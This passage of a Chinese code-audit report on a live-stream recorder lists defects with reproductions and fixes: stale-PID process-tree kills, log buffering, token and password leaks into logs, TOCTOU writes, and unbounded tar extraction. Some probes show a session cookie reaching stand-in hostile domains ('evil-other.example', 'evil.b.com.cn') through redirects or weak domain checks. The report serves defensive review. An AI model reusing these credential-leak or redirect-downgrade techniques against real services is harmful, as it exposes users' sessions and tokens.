- **修复建议**：两处 `except` 补 `UnicodeDecodeError`（或并入 `(OSError, UnicodeDecodeError, configparser.Error)`），`main_window.py:457,461` 处亦可用安全包装兜底；补「GBK 编码 config.ini 偏好读取回退默认不抛错」单测。
- **修复成本**：极低。

#### M-49 GUI 录制子进程自然结束回收时不清 `_cleanup_target_pid`，退出清理对陈旧 PID 执行进程树强杀
- **位置 / 类型**：`src/gui_qt/recorder.py:218`（`start` 时写 `self._cleanup_target_pid = proc.pid`）、`:379`（只在 `_stop_worker_body_impl` 主动停止分支清 `None`）、`:139-142`（`reclaim_after_natural_end` 只调 `_clear_process()`）、`:417-421`（`_clear_process` 只清 `_process`/`_process_pid`/`_running`，**不清** `_cleanup_target_pid`）、`:402-407`（`_shutdown_worker_body` 在 `proc is None` 时取 `child_pid = self._cleanup_target_pid` 传给 `cleanup_process_tree`）| 缺陷（陈旧 PID 误杀进程树）/ 中等。
- **主控复核实测**：不触发真实 taskkill，用桩替换 `rec_mod.cleanup_process_tree` 为记录 PID 的 lambda 后驱动真实对象方法：设置 `_process=pid 4242`、`_cleanup_target_pid=4242` 模拟自然结束，调用 `reclaim_after_natural_end(5)` 后实测 `_process=None` 而 `_cleanup_target_pid` 仍为 **4242**；再调用 `_shutdown_worker_body()`，捕获到传给 `cleanup_process_tree` 的 PID 为 **`[4242]`**（随后真实实现会执行 `taskkill /F /T /PID 4242` 或 POSIX 按父 PID 树杀）。
- **影响**：录制子进程自然退出（如主播下播退出、用户手动关黑窗）被 `reclaim` 回收后，原 PID 进入操作系统 PID 复用池；用户之后点 GUI「彻底退出」（此时 `is_running()` 为 False，连退出确认提示都不会弹），后台清理仍对几十分钟前记录的陈旧 PID 发出递归强杀——若该 PID 已被其他无关程序（如编辑器、浏览器渲染进程）复用，将误杀该无关进程及其整棵子进程树。`_cleanup_target_pid` 原本的设计意图（源码注释 `:397-401` 内的历史标记 `M-79`）是清理**未死利索的子进程**，而自然结束回收已经确认子进程退出，理应同步失效该记录。
- **修复建议**：在 `reclaim_after_natural_end`（或统一在 `_clear_process` 中，并核对 `_stop_worker_body_impl` 调用顺序确保在树杀完成后再清）将 `self._cleanup_target_pid = None`；或在 `cleanup_process_tree` 调用前二次校验该 PID 对应的进程名/命令行确实属于本实例拉起的录制进程。补「自然 reclaim 后 shutdown 不再传入旧 PID」单测。
- **修复成本**：低。

#### M-50 GUI 录制子进程 stdout 攒满 10 行才投递且无空闲刷新，常规监控静默期日志长时间卡在后台线程
- **位置 / 类型**：`src/gui_qt/recorder.py:425-466`（`batch: list` 局部缓冲，`:465` 只在 `if len(batch) >= _READ_BATCH_SIZE:`（`:45` 常量 = 10）时 `flush_batch()`，其余 flush 只在 EOF/退出分支；`:441` `line = proc.stdout.readline()` 在阻塞管道无数据时直接阻塞，因此下方 `:453-460` 的空闲 `idle_wait` 累加分支平时根本不会执行）| 缺陷（输出缓冲不刷新导致界面假死感）/ 中等。
- **主控复核实测**：启动真实子进程 `python -u -c "print('L1'); print('L2'); time.sleep(3)"`（输出 2 行后静默存活），起线程调用真实 `_read_output` 并在内存队列收集 `_push` 项：1.2 秒后读取队列长度实测为 **`0`**（进程仍在正常运行、已输出的 2 行全部被压在 `batch` 列表里没投递），直到子进程被终止触发 EOF 才把缓冲倒出。
- **影响**：主录制进程 `main.py` 的典型工作模式是「一轮检测输出几行 → 进入最长 120s 的循环休眠等待」——这些状态行凑不满 10 行就无限期滞留在读取线程的局部 `batch` 中，GUI 日志页在长达一两分钟里完全不更新、看起来像 GUI 卡死或录制线程未工作，严重损害可观测性。
- **修复建议**：改用带空闲超时的读取机制（POSIX `selectors` / Windows 读线程队列超时读取）或在每次 `readline` 收到行后记录上次 flush 时间戳并起辅助唤醒（`threading.Timer` 或主线程 `QTimer` 拉取时顺带冲刷未满 batch），保证距上次 flush 超过 0.5–1s 时即使未满 10 行也投递。补「不足 10 行 + 静默 1s 也能 drain 到」单测。
- **修复成本**：低～中。

#### M-51 GUI 启动只回填字体偏好到下拉显示值，既不装载自定义字体文件也不应用所选 family
- **位置 / 类型**：`src/gui_qt/main_window.py:469-470`（`_resolve_initial_theme_and_scale` 只把 `_font_file_pref` / `_selected_font_family` 赋值为配置读取结果）；`app.setFont` 仅出现于 `:697`（`_apply_font_family` 内），调用者只有 `on_font_change`（`:676`）与 `on_import_font`（`:699`）；`QFontDatabase.addApplicationFont` 仅出现于 `on_import_font`（`:726` 一带）| 缺陷（持久化偏好功能失效）/ 中等。
- **主控复核**：用 AST 遍历 `MainWindow` 类所有方法找出所有字体应用调用点，确认只有 `on_font_change`（调 `_apply_font_family`）与 `on_import_font`（调 `addApplicationFont` 和 `_apply_font_family`）两个交互事件处理函数会真正设置应用字体，`MainWindow.__init__` 及其启动初始化链没有任何一处调用 `_apply_font_family` 或注册 `_font_file_pref` 字体文件。P11 的 offscreen 真实 `MainWindow` 探针也实证：预写 `gui_font=Consolas` 后构造窗口，`app.font().family()` 仍是初始 `'Arial'`，而 `mw.font_combo.currentText()` 却显示 `'Consolas'`（P11 已核读 `on_import_font` 的「下次启动须能重新装载」注释承诺）。
- **影响**：用户在 GUI 导入自定义字体或选定某个系统字体后重启程序，下拉框显示的仍是已保存字体（误导用户以为设置已生效），实际整个 GUI 渲染使用的还是系统默认字体；若导入的字体未安装到系统字体目录，`_apply_font_family` 的可用族检查（`family not in self._available_families()`）还会把它拦掉。
- **修复建议**：在 `__init__` 构建 UI 完成后增加显式的启动字体恢复步骤：若 `_font_file_pref` 指向的文件存在则先调 `QFontDatabase.addApplicationFont` 注册并加入 `_imported_font_families`，随后对非空 `_selected_font_family` 调用 `self._apply_font_family(self._selected_font_family)`（注意避免触发保存信号回写循环）。补 offscreen 启动偏好恢复用例。
- **修复成本**：低。

---

### 4.8 独立发行副本凭据防线差分回灌残留（M-52～M-54，主控均已独立复跑，处置状态：未修）

> 这三项与 **S-02**（首请求入口无内网闸）同源，属于主线已完成但**未回灌到 `scripts/douyin_live_recorder_standalone.py` 孪生副本**的中等凭据/脱敏差分（AGENTS 工程纪律明确要求「主线安全修复须核对 standalone 孪生副本」，白名单 #12 不豁免安全防线漏回灌）。

#### M-52 standalone 跨源重定向未剥 Cookie，且拦截异常把含 query token 的 `newurl` 写入日志
- **位置 / 类型**：`scripts/douyin_live_recorder_standalone.py:215-219`（`_HopGuardRedirectHandler.redirect_request` 只判 `_untrusted_stream_target_reason(newurl)` 后直接 `return super().redirect_request(...)`，跨源不剥头；`:218` 拒绝时抛 `urllib.error.URLError(f"重定向目标不可信({reason}): {newurl}")` 直接嵌入完整 `newurl`）与 `:297-298`（`http_request` 捕获后拼 `f"HTTP 请求失败: {type(e).__name__}: {e} | url={strip_query(url)}"` 落日志）| 安全（跨源凭据外带与签名 token 入日志，主线 M-03 未完全回灌）/ 中等。
- **主控复核实测**：调用 `_HopGuardRedirectHandler().redirect_request` 传带 `Cookie: sid=secret` 的请求从 `https://cdn.example/a.m3u8` 跳 `https://evil-other.example/b.m3u8`（第三方域、公网非内网所以 `_untrusted_stream_target_reason` 返回 None 放行），实测返回的 `out.headers` 仍含 `'Cookie': 'sid=secret'`。而 urllib 标准库 `HTTPRedirectHandler` 只自动剔除 `content-length`/`content-type` 等，跨源 Cookie 会随之发往新域。另 `:218` 的异常文本含未 `strip_query` 的 `newurl`，当 `newurl` 指向内网触发拦截时，异常经 `:298` 的 `{e}` 原样把带 `wsSecret`/`token` 的 query 写入 `logs/standalone.log`（尽管 `:269-271` 刚注释声明脱敏承诺）。
- **影响**：配置 Cookie 的平台请求或带 Cookie 拉 HLS 清单发生跨域 302 时 Cookie 外泄；重定向到内网被拦截时，目标 URL 里的签名 token 明文进长期轮转日志。
- **修复建议**：`redirect_request` 调 `super()` 拿到 `new_req` 后比较 `(scheme, hostname, port)`（归一默认端口与尾点），跨源删除 `Cookie`/`Authorization` 及凭据头；`:218` 抛错文案把 `{newurl}` 改为 `{strip_query(newurl)}`（或更彻底在 `http_request` 日志包装 `e` 时也过脱敏函数）。
- **修复成本**：低。

#### M-53 standalone `_registrable_domain_lite` 漏二级公共后缀表，跨 `com.cn`/`co.uk` 等注册域误判同域保留 Cookie
- **位置 / 类型**：`scripts/douyin_live_recorder_standalone.py` 中 `_registrable_domain_lite`（子代理 P13 实读定位为 `:1437-1458`，核心 `return ".".join(labels[-2:])` 实现；符号名锚点经主控探针实测确认）与 `_headers_for_derived_hop_lite` 的同域 Cookie 判据；对照主线 `src/stream_select.py:618-626`（有 `_TWO_LEVEL_PUBLIC_SUFFIXES` 时退取后三段，3 段时返回 `""` 让调用方走剥 Cookie 保守分支）| 安全（跨注册域凭据外带）/ 中等。
- **主控复核实测**：调用 standalone 的 `_registrable_domain_lite("cdn.a.com.cn")` 与 `_registrable_domain_lite("evil.b.com.cn")` 两者都返回 **`"com.cn"`**；用 `_headers_for_derived_hop_lite("https://cdn.a.com.cn/live/list.m3u8", "https://evil.b.com.cn/live/seg.ts", {"Cookie": "session=secret", ...})` 实测返回头中**仍保留 `Cookie`**（True）。
- **影响**：被投毒或异常的 m3u8 正文若把变体或分片地址指向另一个恰好以 `com.cn`/`co.uk`/`co.jp` 等二级公共后缀结尾的不同注册域（从 `cdn.a.com.cn` 跳到 `evil.b.com.cn`），副本误判为同域而携带平台 Cookie 发探针；主线 `stream_select` 已有二级公共后缀退位保护，独立副本未同步（注释却声称与主线 `_registrable_domain` 同判据）。
- **修复建议**：把主线 `src/stream_select.py` 的 `_TWO_LEVEL_PUBLIC_SUFFIXES` 集合与「末两段为公共后缀时退前三段、仅 3 段时返回 `""`」规则完整回灌 `_registrable_domain_lite`，补 `cdn.a.com.cn` → `evil.b.com.cn` 应剥 Cookie 的差分测试。
- **修复成本**：低（若顺带在 P14 区域精确核对函数起止行号，建议以符号名锚点定位）。

#### M-54 standalone `host_of` 未剥 `user:pass@` userinfo 且多处日志直插未 `strip_query` 的原始 `{url}`，口令与签名 token 明文入日志
- **位置 / 类型**：`scripts/douyin_live_recorder_standalone.py:337-346`（`host_of` 取 `tail.split("/", 1)[0]...` 未做 `.rsplit("@", 1)[-1]`）与日志行 `:2280`（`warn(f"{host} 处于熔断状态，本轮跳过: {url}")`）、`:2288`（`warn(f"{stream.error} | {url}")`）、`:2368`（`info(f"[{host}] ===== 第 {round_no} 轮 =====")`）、`:2373`（`error(f"房间处理异常: {type(e).__name__}: {e} | {url}")`）| 安全（敏感信息入日志）/ 中等。
- **主控复核实测**：调用 `sa.host_of('https://user:pass@live.douyin.com/x')` 实测返回字符串 **`'user:pass@live.douyin.com'`**（含明文 `user:pass`），该返回值不仅进入 `:2368` 每轮 `info` 日志与 `:2277` 熔断键，还带进了 `:2280` 熔断告警；同时上述 4 处日志行（Read 原文确认）都直接插值完整 `{url}` 而未走 `strip_query(url)`——带 `wsSecret`/`auth_key`/`token` 的流地址在常规熔断、解析报错与异常路径都会把完整 query 写进 `logs/standalone.log`，与 `:269-271` 刚声明的「url 内嵌前经 strip_query」脱敏承诺矛盾。主线 `src/scheduler.py` `host_of` 已修 `.rsplit("@", 1)[-1]`（`scheduler.py:533` 一带注释甚至自承「standalone 实测尚未剥 userinfo，待同步」，主控/分区核实）。
- **影响**：用户自定义带账密的流地址或带防盗链签名 query 的流地址，在熔断与报错日志里把口令和签名 token 长期明文落盘；`host` 拼进熔断 key 也使同一服务器不同口令 URL 共享错误 key。
- **修复建议**：`host_of` 在 `.lower()` 前补 `.rsplit("@", 1)[-1]`（剥掉 `@` 前 userinfo）；上述 4 处日志行把 `{url}` 统一改为 `{strip_query(url)}`（`strip_query` 也宜同步剥 userinfo，或统一过 standalone 自带脱敏函数），把带 userinfo 与带签名 query URL 的日志输出加入自检/回归测试。
- **修复成本**：低。

---

## 5. 轻微问题（L 组，按族合并为 12 个族；每条仍标明具体行号/范围、类型、严重度与建议）

> **统一处置状态**：以下全部条目状态均为**未修（2027-01-01，只读审查）**，严重度均为**轻微**（含少量「备案/待确认」观察项，已单独注明）。标「已主控实测」的由主控独立跑过，其余注明「分区 Read/AST 核证」的已经主控抽查对应行号与上下文属实。

### L-01 结构度量与异常吞噬备案（线索汇总，不逐条判为缺陷）
- **位置 / 类型**：全仓 AST 扫描（`ast_probe.py`；阈值：函数 ≥200 行、嵌套 ≥6 层、形参 ≥9 个、未入 `with` 的 `open()`、子进程调用无 `timeout=`、`except ...: pass` 按 ±4 行有无归因注释分档）| 代码质量·可维护性 / 轻微（备案）。
- **实测读数**（Python 3.15.3 `ast.parse`，全仓 263 个 `.py` 全部解析成功、重复顶层定义 0）：

| 判据（阈值见上） | 全仓 263 文件命中 | 源码口径（剔除 `tests/` 与 `.agents/`） | 代表位置（源码口径） |
| --- | ---: | ---: | --- |
| 函数 ≥200 行 | 13 | 12 | `src/web_api.py:554` `create_app`（1016 行）、`main.py:5002` `main`（901 行）、`main.py:3944` `start_record`（806 行）、`main.py:1116` `check_subprocess`（506 行）、`src/stream_select.py:936` `_validate_stream_url`（282 行）、`src/gui_qt/theme.py:227`（279 行） |
| 嵌套 ≥6 层 | 34 | 27～29（含少量路径边界） | 主分布仍在 `main.py`、`spider.py`、`build_exe.py` 深层平台解析 |
| 形参 ≥9 个 | 10 | 9 | `msg_push.py:296` `send_email`（10）、`msg_push.py:457` `bark`（11）、`:519` `ntfy`（13）等 |
| `except ...: pass` 且 ±4 行无归因注释 | 38 | 33 | `gui.py:30,51`、`main.py:189` 等（多数为编码/收尾小兜底） |
| `open()` 未入 `with` | 13 | 9 | `main.py:1169`、`src/danmaku_monitor.py:112,126`（缓存句柄）、`src/srt_writer.py:125`、`web.py:192` 等（句柄由字段托管，泄漏面见 L-02） |
| 子进程无 `timeout=` 关键字 | 31 | 13（另有 4 处为 `.agents` 脚本） | `build_exe.py:362`（PyInstaller 构建长任务无 timeout）、`main.py:1177`（长驻录制 Popen 有守护循环）、`scripts/run_gates.py:319`（自管 wait 超时，树杀不全见 M-18）、GUI 外部打开文件管理器 Popen 等（多数由外层预算覆盖） |
| 危险原语 `eval`/`exec` | 3 | **0** | 3 处全在 `tests/` 的 AST 受控提取 `exec` 探针（`test_danmaku_platform_strip.py:65`、`test_regression_main.py:246,555`） |
| 疑似未用 import（近似） | 30 | 3 处主代码 + 1 处 `.agents` | `main.py:137 get_status`、`:140 _validate_stream_url`、`:158 _run_ffmpeg_checked`（均为注释锁定的测试 patch 导出，不删） |

- **建议**：超大函数（`create_app` 1016 行、`main` 901 行）后续随功能重构按路由注册/阶段职责切分；不要为凑数字批量删带回归锁注释的导出或改长驻 Popen。成本：高（随重构渐进消化）。

### L-02 共享可变引用、缓存固化与后台任务残留小项族
- **位置 / 类型**：缺陷（共享引用/缓存/唤醒边界）/ 轻微。
  - **Cookie 缓存三条返回路径仍共享可变 dict 引用**（`src/cookie_cache.py:231`、`:243`、`:331` `return entry[0]`/`return cookies`，而同文件 `:263` 已对等待者返回 `dict(...)` 副本并注明 L-02 目的）：主控内存实测拉取者把第一次返回 dict 改值后第二次缓存命中返回被污染的 dict。主控抽查生产消费方（`src/spider.py:2404` `home_cookies.get(...)`、`src/ttwid.py:146` `cookies_dict.get(...)` 等）均为**只读**，无当前 mutating 调用方，故从子代理报的 M 降级为 L（见 §7.2）。
  - **手填/外部 `ttwid` 未校验字符集与长度即缓存 30 分钟**（`src/ttwid.py:127` `return raw if raw.lower().startswith("ttwid=") else f"ttwid={raw}"`、`:174` 发请求前先 `_cache_ttwid(cfg, ...)` 缓存）：分区探针实测 configparser 多行值中的换行坏值会被缓存 30 分钟，用户修正 `config.ini` 后仍持续命中旧坏缓存；`Set-Cookie` 含引号/分号值经解析后拼 Cookie 也会拼坏（h11 会拒绝含 CRLF 头注入，不构成 CRLF 注入）。
  - **`ws_client.close()` 不唤醒退避 sleep 协程**（`src/ws_client.py:313,330` `await asyncio.sleep(_backoff_delay(...))` 与 `:451-455` `close()` 只置 `_stopped = True` 不唤醒）：主控 Read 确认退避期间 `close()` 后任务最长还要挂到单次退避结束（默认参数约几十至 ~104s）才醒来退出。
  - **弹幕边车句柄缓存无最大打开数/空闲淘汰**（`src/danmaku_monitor.py:112,126` 缓存进 `self._files`（`:176`），仅按单路径 `close` 指令移除）：当前生产单路径写入故影响小，多路径枢纽场景下 fd 随历史路径只增不减。
- **影响与建议**：上述单项当前生产触发面均小，但一旦调用方改为就地改 dict 或出现坏 ttwid 配置，排查成本高。建议：`fetch_cookies` 三处统一返回 `dict(...)` 副本（存缓存时也存副本）；`_cache_ttwid` 前用 `re.fullmatch(r"[A-Za-z0-9._%~+-]{1,512}", token)` 白名单校验并剥首尾引号，非法值不缓存；`close()` 用 `asyncio.Event` + `asyncio.wait(..., FIRST_COMPLETED)` 打断退避 sleep；句柄缓存设小容量 LRU 淘汰（注意同一 path 多房间共享时只关淘汰引用计数为 0 的句柄）。成本：低～中。

### L-03 死代码、零生产调用入口与注释失实/过期族
- **位置 / 类型**：质量/逻辑（死代码与文档误导）/ 轻微。
  - **零生产调用且带配置改写副作用的旧解析函数**（`src/spider.py:5140-5224` `get_huajiao_sn`：内部同步改写 `URL_config.ini` 并注释用户 URL，跨仓 AST 引用统计唯一引用是测试 `tests/test_spider_hardening.py`）：留着容易让后人误改旧链路或误调。
  - **恒真包装与过时函数名注释**（`src/spider.py:5502` 已早退 `if not json_str: ... return result`，`:5507` 又套 `if json_str:` 必真；`:5701,5807` 注释仍提已合并的内部函数旧名；`src/spider.py:1342-1350` 快手旧 list 分支注释自认上游已不再下发但缺 `or []`）。
  - **`_probe_seq` 只增不读，注释声称代数比对**（`src/scheduler.py:154-160` 注释与 `:175` 自增，生产无任何读取点，去陈旧只靠线程身份比对）：维护者误以为有代数门控。
  - **录后零生产调用函数已部分登记备案**（`src/video_postprocess.py:219` `segment_video` 与 `:347` `converts_m4a`：Grep 确认生产调用点仍为 0，`main.py` 注释已有登记，但模块头注释仍有过时叙述——属已登记备案，仅建议清理或接线）。
  - **「patcher 统一过码另案待办」注释已过时**（`src/utils.py:1191-1193` 与 `src/notify.py:208` 均写「patcher 治本列为另案待办」；实际 `src/logger.py:112-125` 早已注册 patcher 对 message 过码，只是 traceback 未覆盖，见 M-02）：注释描述滞后于实现，误导读者以为 message 层仍未过码。
  - **`main.py` 分发表与准入白名单不一致**（见 L-05 或此处——为免重复，统一放在 L-05 契约表内）。
- **建议**：确认无外部插件依赖后删除 `get_huajiao_sn` 及其单测或迁入现行链路（去掉旧配置改写副作用）；删恒真 `if json_str`、更新注释；删 `_probe_seq` 死字段及只断言其自增的测试；同步更正 `utils.py`/`notify.py` 中 patcher 的过时注释（注明 message 已盖、exception 待 M-02 收口）。成本：低。

### L-04 正则、JSON、URL 后缀与 SRT 解析小边界族
- **位置 / 类型**：缺陷（解析边界）/ 轻微。
  - **超深嵌套 JSON 的 `RecursionError` 穿透 `_loads_dict`**（`src/spider.py:440-459`：深度上限在 `json.loads` 之后才检查，`except` 只捕 `json.JSONDecodeError`）：主控在隔离子进程中用 50,000 层嵌套 JSON（约 300KB，远低于 8MB 字符上限）实测抛出 **`RecursionError: Stack overflow ... while decoding a JSON object`**（未返回 `{}`）。影响：2000 层左右会被事后 64 层检查安全拦下返回 `{}`，只有超深（约上万层以上）才穿透 `_loads_dict` 跳到外层装饰器吞成 `is_live=False`，跳过局部回退。建议 `except (json.JSONDecodeError, RecursionError):` 并可在解析前做括号深度粗扫。
  - **`_sort_play_urls_by_bandwidth` 数量不一致时用 `.get(purl, 0)` 兜底与调用方注释不符**（`src/spider.py:96-103` 注释说长度不一致用 `.get` 兜底；`get_play_url_list:584` 注释却承诺「仅当带宽标记数量与 URL 数量一致才按带宽降序，否则保留原始顺序」）：主控实测传入带宽数少于 URL 数的子集时仍 zip 配对排序，可能把高带宽 URL 配错低带宽。建议按清单行序成对提取 `(bandwidth, url)` 而非两个独立列表 zip，并统一两处注释。
  - **YY 与千度热播正则硬编码换行符互斥**（`src/spider.py:1843,1847` 写死 `,\n\s+`；`:3503,3507,3512` 写死 `\r\n`）：分区探针实测换行形态一换就整组失配判离线。建议统一改 `\r?\n`。
  - **YY `cid` 正则捕获后裸拼 JSON**（`src/spider.py:1855-1861`，`re.DOTALL` 的 `.*?` 跨行捕获拼进 `cidstr` JSON 字符串）：建议改 `json.dumps` 并对 cid 限短字符集。
  - **百度 FLV 未先剥 query 就按最后一个点截断**（`src/spider.py:4719` 一带 `flv.rsplit(".", maxsplit=1)[0]` 在剥 query 之前执行）：分区探针实测 `...abc.flv?token=a.b` 拼出 `...abc.flv?token=a.m3u8` 坏 HLS 地址。建议先 `urlsplit` 取 path 去 `.flv`。
  - **抖音纯 HLS 房间降级下标原地不动**（`src/stream.py:551-564`：无 `flv_pairs` 时 `else: index = m3u8_idx` 原样重选刚探测失败的那一档 m3u8，违背 `:552` 注释「向相邻档降级」）。建议按 `m3u8_idx` 计算相邻档。
  - **`_pad_list` 原地修改调用方传入的列表**（`src/stream.py:404-412` `url_list.append(url_list[-1])`）：若平台只有 2 个候选而非真实 6 档（如微博旧形态）会被当成画质填充且污染上游 dict。
  - **用整串子串 `.m3u8`/`.flv` 判断格式**（`src/stream_select.py:1018` `".m3u8" in url.lower()`、`:1307`、`index.html:209` `videoUrl.includes('.m3u8')` 与 `:247` `.flv`）：query 里带 `.m3u8` 的非清单 URL 会误入 HLS 分支，`index.html` 还大小写敏感。建议统一走 path 后缀小写判定（Python 用 `_stream_path_suffix`，JS 用 `new URL(u).pathname.toLowerCase().endsWith(...)`）。
  - **SRT 续写已有文件重置块号与时间基准**（`src/srt_writer.py:122-135` 追加模式 `open(path, "a", ...)` 后重置 `_index=0`、`_last_end=None`）：主控用两个 `SrtWriter` 先后写同一 `base_filename` 实测 `sub_000.srt` 中出现两个块号都是 **`1`** 的条目。建议追加非空文件时先扫描最大块号与末条结束时间续接，或不回退重开已完成分片。
- **建议**：上述均为独立小修复点，按右侧各句执行，每项补 1 条纯内存反向用例即可（不碰网络）。成本：低。

### L-05 Python 契约、超时回收与脚本退出码细节族
- **位置 / 类型**：缺陷/逻辑（契约细节）/ 轻微。
  - **`run_node_script_async` 内外层同值 `timeout` 导致外层先超时取消包装 future、回收落在后台**（`src/utils.py:326-366`）：主控 Read 确认 `:361` 注释明确写「外层预算刻意与内层同值：调用方拿到的最坏等待就是 timeout」——因此「同值」本身属刻意设计（不按缺陷豁免新报），但后果是调用方收到的是 `asyncio.TimeoutError` 而非 `:340` 注释说的原样上抛 `subprocess.TimeoutExpired`，且树回收发生在后台线程稍后时刻；建议外层预算改 `timeout + _NODE_REAP_TIMEOUT_SECONDS` 让内层先回收，或在注释如实写明调用方收到 `TimeoutError` 类型（与分区 P08-07 的实证一致，主控归为轻微备案而非推翻同值设计）。
  - **`strip_cross_origin_credentials` 用原始 netloc 比较同源，默认端口显式/省略不对称**（`src/async_http.py:640-647`）：主控构造 `httpx.Request` 实测 `https://a.com/x → https://a.com:443/y` **剥掉** `x-api-key`（误判跨源），而反向 `https://a.com:443/x → https://a.com/z` **保留**凭据；`https → http` 正确剥净（无降级泄露）。建议比较前把 `port or (443 if scheme=="https" else 80)` 与 host 归一小写/剥尾点统一后比较（避免同源跳显式 443 端口丢鉴权头导致 401）。
  - **`is_credential_key` 漏中段/非前缀词 `credential` 等**（`src/utils.py:1216-1221`）：主控确认 `X-Api-Key` 已修 True、`X-Api-Version` 反向 False；分区实测 `X-Credential`/`X-Custom-Secret` 为 False（`X-Credential` 若对剥头启用可跨源外带）。建议剥头专用谓词补 `credential` 词与 `secret` 词尾边界匹配（保持 `X-Api-Version` 不误剥）。
  - **录后脚本不检查 `returncode` 且同步阻塞期间房间 `recording` 状态未清**（`src/notify.py:213-245` 读完 stdout/stderr 只打印，无 `process.returncode` 判断；调用点 `main.py:1558` 同步调用而 `recording` 清理在其后）：非零退出且 stderr 为空时不产生任何失败提示。建议非零码打 warning 并附脱敏尾部摘要，脚本执行改后台线程或先清理状态再跑。
  - **`PLATFORM_HOST` 准入与 `_PLATFORM_RESOLVERS` 分发表覆盖不齐**（`main.py:729` 有 `"3.cn"` 但 `jd` 系仅 `"eco.m.jd.com"`，分发表 `main.py:3454` 却匹配 `m.jd.com`；分发表 `main.py:3414` 匹配 `"www.plive.kr"` 但 `PLATFORM_HOST` 70 项中无任何 `plive.kr`——主控 AST 提取 `PLATFORM_HOST` 实测确认）：用户粘贴 `m.jd.com` 或 `www.plive.kr` 这类分发表支持解析的链接时，在 `main.py:5679` 准入失败并于 `:5713` **被自动加 `#` 注释掉**，永远进不了对应 resolver。建议补 `m.jd.com`（按平台真实需求）与 `plive.kr` 到 `PLATFORM_HOST` 或加「resolver 主域至少一个代表 host 可准入」不变量测试。
  - **`smoke_test.py` 无 `base_url` 的非 URL 字符串在 `try` 外构造 `Request` 退 `rc=1` 而非契约 `rc=2`**（`scripts/smoke_test.py:216-223` 原样返回非 `http(s)` 串、`:277` `urllib.request.Request` 在 `:279` `try:` 之外）：主控子进程跑 `smoke_test.py -c <临时json>`（配置 `{"checks":[{"url":"not-a-url"}]}`）实测抛 `ValueError: unknown url type` 并以 **rc=1** 退出（而其它畸形字段已正确退 2），会被 CI 包装当面板故障重试。建议把 `Request` 移入 `try` 或在 `load_config` 校验解析后 URL 的 scheme 白名单（无 scheme 归配置错退 2）。
  - **`sync_metadata.py` 缺 `[project]` 节时裸抛 KeyError 退 `rc=1`**（`scripts/sync_metadata.py:67` `data["project"]` 在 `:60-66` 的 `try` 之外，违背 `:63-64`「不得以 rc=1 裸栈冒充结论」注释）；同类 `scripts/sync_version.py:45-49` 文件读取异常不捕 OSError 退 1。建议把键访问纳入 try 并在 KeyError 时 `sys.exit(2)`。
  - **`video_postprocess.py` 二次超时后退出 `with Popen` 触发无超时 `wait()`**（`src/video_postprocess.py:197-210`）：`with subprocess.Popen(...) as process:` 内二次 `communicate(timeout=10)` 超时 `raise` 时会进入 `Popen.__exit__`，Python 标准库 `__exit__` 先关管道再调**无参 `self.wait()`**（无 timeout），若子进程处于不可中断状态后处理 worker 仍会挂住；且 `:206` 注释「输出取已读到的部分」与实际向上抛 TimeoutExpired 不符。建议去掉该处外层 `with` 托管或自定义有界退出收尾，修正注释。
  - **平台解析 `try` 包整个 handler 导致解析网络异常也按「未识别」不计 `record_error`（宽于注释承诺的捕获范围，轻微观察）**（`main.py:3474-3493` 与调用分支 `main.py:4038-4042`）：主控 Read 确认 `:3471-3473` 注释本意是兜「cookie/token 回写失败不应把已拿到的流地址丢弃/计入熔断」，但 `try` 包住了整个 `handler(ctx)`，使 handler 内的网络/超时异常也走 `ctx.unrecognized = True` 并由 `:4038-4042` 延迟 continue（不计 `record_error`）。吞异常本身有 `:3473`「失败只告警」出处故不列 M；建议把 `try` 收窄到回写段或在注释说明为何解析异常也不进按 host 熔断。
  - **冒烟 `_finish` 在 `expect_alive=True` 下放过「自行退出但 rc=0」的产物**（`build_exe.py:2635-2637` 及调用点 `:2648,2750,2769`）：`_finish` 判据为 `if expect_alive and not still_running and proc.returncode not in (0, None): raise`。三个冒烟入口（`cli`/`web`/`gui`）都传了 `expect_alive=True`，若打包后的 GUI/CLI 进程在超时窗口内自行退出但退出码恰好为 0 且输出不含 `FATAL_MARKERS`，`_finish` 不抛错继续打印 `[smoke:...] 通过 ✅`（Web 有 `:2652` 起 HTTP 探活环节部分缓解，CLI/GUI 无此兜底）。建议 `expect_alive=True` 时要求到期 `still_running` 为真（除非命中显式登记的早退白名单场景）。
- **建议**：按各子项一句话改动即可，多数成本极低～低。

### L-06 运行时安装、解压与下载重定向残余小边界族
- **位置 / 类型**：缺陷/安全（本地安装边界与资源）/ 轻微。
  - **Node zip 独占创建失败后的非独占回退 `open("wb")` TOCTOU**（`src/node_install.py:361-367`：`open_exclusive` 抛 `FileExistsError` 后先 `is_symlink()` 检查再 `open(..., "wb")`；文件名为固定可预测名）：主控 Read 确认。外层有目录锁（防协作进程），但对有本目录写权限的非协作本地主体，在 `is_symlink` 检查与 `open` 之间换符号链接可截断任意可写文件。建议回退分支先安全 unlink 普通文件后重试 `open_exclusive`（失败即返回 False），删掉裸 `open("wb")`。
  - **Linux `tar.xz` 解压无成员数上限，0 字节文件可绕过字节与压缩比检查**（`src/ffmpeg_linux_download.py:680-695`：`member.size` 累计为 0 且单成员 <10MB 时两个阈值条件均不触发）：主控 Read 算术确认。百万级小文件/目录条目会使 `getmembers()` 物化大量对象并耗尽 inode。建议加 `len(members) <= 10000` 之类的总条目硬顶。注：构建侧 `build_exe.py` 的解压无上限问题更严重，已列 M-21。
  - **下载与探针请求自动跟随重定向，不校验跳转后 scheme/host 是否仍为 HTTPS/非内网**（`src/ffmpeg_master_download.py:410` `_probe` 与 `:479-482` `allow_redirects=True`、`src/ffmpeg_master_download.py` 及 `src/ffmpeg_install.py`/`src/node_install.py` 同类默认跟随；构建侧 `build_exe.py:1131` `urlopen(sig_url)`、`:1625` 清单 `urlopen(url)` 亦只在校验跳转前 URL 后使用默认 `HTTPRedirectHandler`）：主控 Grep 核实构建 `urlopen` 四处均无自定义重定向 handler。初始 URL 多为 HTTPS（已核），但若上游/镜像返回 302 到 `http://`（明文降级）或内网地址会自动跟随；其中 master ffmpeg 走 TOFU 模型时明文降级下载内容可被链路替换并写入基准（需先控制上游响应或 DNS）。建议自定义 `HTTPRedirectHandler` 在每跳 `redirect_request` 中重跑主机白名单与 `https` 强制检查（GitHub 产物跳官方 assets CDN 走显式 CDN 域白名单）。
